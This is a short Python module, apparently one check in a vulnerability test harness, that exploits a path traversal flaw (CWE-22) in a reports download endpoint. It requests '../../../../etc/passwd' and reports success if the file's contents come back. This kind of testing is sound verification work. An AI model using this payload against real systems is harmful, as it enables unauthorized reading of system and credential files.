"""V-06 Path Traversal (CWE-22) — GET /api/v1/reports/download?file= joins without sanitising."""

from __future__ import annotations

from urllib.parse import quote

from common import http

VULN_ID = "V-06"
TITLE = "Path Traversal"


def exploit(ctx):
    target = "../../../../etc/passwd"
    resp = http(
        "GET",
        ctx.url("/api/v1/reports/download?file=" + quote(target, safe="")),
        headers=ctx.auth("driver"),
    )
    if resp.status == 200 and "root:" in resp.body:
        first_line = resp.body.splitlines()[0][:80]
        return True, f"read outside the reports directory via {target}: {first_line}"
    return False, f"HTTP {resp.status}: {resp.body[:140]}"
